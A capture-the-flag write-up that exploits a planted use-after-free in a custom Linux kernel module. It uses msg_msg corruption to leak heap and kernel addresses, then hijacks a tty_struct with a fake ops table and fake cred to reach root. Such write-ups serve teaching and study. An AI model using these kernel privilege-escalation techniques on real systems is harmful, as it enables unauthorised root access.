## TinyKnight

## Handout

We get a single `tinyknite.iso` and a `run.sh`. The run script boots it in QEMU:

```
qemu-system-x86_64 -cdrom server.iso -m 256M -nographic -monitor none -no-reboot
```

If KVM is available it adds `-enable-kvm -cpu host`, otherwise it falls back to `-cpu qemu64,+smap,+smep`. The guest is a tiny custom Linux system with a simple shell running as uid 1000, `/flag` owned by root with mode `0400`, and a misc device `/dev/tinymod` with mode `0666`.

The kernel config is deliberately friendly to heap exploits: `CONFIG_SLAB_FREELIST_RANDOM` and `CONFIG_SLAB_FREELIST_HARDENED` are both off, `CONFIG_SLAB_MERGE_DEFAULT` is off, and KASAN/hardened usercopy are disabled. KASLR, SMEP and SMAP are enabled.

The module itself can be found in the initrd. Its ioctl interface is tiny:

```c
#define CMD_ALLOC 0x40107600
#define CMD_FREE  0x40107601
#define CMD_WRITE 0x40107603

#define MAX_CHUNKS 16
#define MAX_SIZE   0x1000

struct req_t {
    unsigned int idx;
    unsigned int size;
    void *buf;
};

struct chunk_t {
    void *ptr;
    size_t size;
};
```

`CMD_ALLOC` does a `kmalloc(req.size, GFP_KERNEL)`, `CMD_WRITE` does a `copy_from_user` into the chunk, and `CMD_FREE` does:

```c
case CMD_FREE:
    if (!chunks[req.idx].ptr) {
        ret = -EINVAL;
        break;
    }
    kfree(chunks[req.idx].ptr);
    /* ptr intentionally left dangling */
    ret = 0;
    break;
```

The pointer is never cleared, so `CMD_WRITE` gives us a use-after-free write with the original chunk size still intact. That is the whole bug.

## Exploit path

The intended target is kmalloc-1024:

- Each `CMD_ALLOC` uses a 0x400-byte chunk, so all 16 chunks live in kmalloc-1024.
- A SysV message with `MSG_SIZE = 0x3d0` allocates `0x30` bytes of `struct msg_msg` header plus `0x3d0` bytes of data - exactly 0x400 bytes.
- Opening `/dev/ptmx` allocates a `struct tty_struct`, which also lands in kmalloc-1024.

Because freelist randomisation is off, SLUB reuses the most recently freed object first. If we free three chunks in the order `c`, `b`, `a`, the freelist becomes `a -> b -> c`. Sending two messages places the first `msg_msg` at `a` and the second at `b`; opening `/dev/ptmx` then puts the `tty_struct` at `c`.

### Turning the UAF write into a leak

Using the dangling slot `a`, we overwrite the header of the first `msg_msg`:

```c
put64(writebuf + 0x00, DUMMY_LIST);   // m_list.next
put64(writebuf + 0x08, DUMMY_LIST);   // m_list.prev
put64(writebuf + 0x10, 1);            // m_type
put64(writebuf + 0x18, LEAK_SIZE);    // m_ts = 0xfd0
put64(writebuf + 0x20, 0);            // next
put64(writebuf + 0x28, 0);            // security
dev_write(fd, a, writebuf, 0x30);
```

The list pointers are set to a fixed harmless writable kernel address (`DUMMY_LIST = 0xfffffe0000002000`) so the unlink performed by `msgrcv` does not fault. More importantly, `m_ts` is changed from `0x3d0` to `0xfd0` - the maximum inline size of a `msg_msg`, while the allocation is still only 0x400 bytes.

Calling `msgrcv` now copies 0xfd0 bytes out of the message object, across the adjacent kmalloc-1024 objects, giving us both the second `msg_msg` and the `tty_struct` in userspace.

To turn that into addresses:

1. The second message was sent with `m_type = MARKER`. In the leak we find `MARKER`; the qword right before it is the second message's `m_list.prev`, which points at the first message's `m_list` - i.e. the heap address of allocation `a`.
2. We scan the leak for the `tty_struct` magic `0x5401` at a 0x400-aligned offset from the reconstructed heap base.
3. At offset `+0x18` in `struct tty_struct` is the `ops` pointer. It points to `ptm_unix98_ops` in kernel text, so the KASLR slide falls out:

```c
kbase = ops - PTM_OPS;   // PTM_OPS = 0x8345e0
```

### Fake tty ops, fake cred

The dangling slot `c` now points at the live `tty_struct` for our `/dev/ptmx` file. `dev_write(fd, c, writebuf, 0x400)` lets us replace its entire contents with attacker-controlled data.

We make the same 0x400-byte object play two roles:

- A fake `struct cred` at the base of the chunk: the uid/gid fields are set to `~0UL`, and the user, user namespace, ucounts and group info pointers are pointed at the real `root_user`, `init_user_ns`, `init_ucounts`, and `init_groups` globals (`kbase + offset`).
- A fake `struct tty_struct` whose `ops` pointer (offset `0x18`) points to a fake `tty_operations` table at `tty + 0x2a0`. The `ioctl` member of `tty_operations` is at offset `0x60`, which is chunk offset `0x300`; we put `commit_creds` there.

```
writebuf + 0x00 : 0x0000000100005401     // magic = 0x5401, kref = 1
writebuf + 0x10 : tty + 0x380            // driver
writebuf + 0x18 : tty + 0x2a0            // ops -> fake tty_operations
...
writebuf + 0x58 : kbase + ROOT_USER
writebuf + 0x60 : kbase + INIT_USER_NS
writebuf + 0x68 : kbase + INIT_UCOUNTS
writebuf + 0x70 : kbase + INIT_GROUPS
...
writebuf + 0x300 : kbase + COMMIT_CREDS  // fake ops->ioctl
```

Then we trigger it:

```c
ioctl(ptmx, 0xdeadbeef, 0);
```

The tty layer calls `tty->ops->ioctl(tty, cmd, arg)`. That dispatches to `commit_creds`, and the first argument is the `tty` pointer itself - which is also our fake `cred` at the start of the same allocation. `commit_creds(fake_cred)` installs uid 0 credentials.

Finally the solver does:

```c
setresuid(0, 0, 0);
execve("/init", argv, 0);
```

`/init` is the shell, so re-execing it now starts a root shell. Then `cat /flag` gives us the flag.

`solver.c` is a static musl binary. `solve.py` builds it, uploads it over the serial console (base64 in 256-byte chunks), runs it. Once the exploit drops into the root shell, the script sends `cat /flag` and prints:

```
nite{3v3n_t1ny_7h3_kn1gh7_1s_m1gh7y}
```
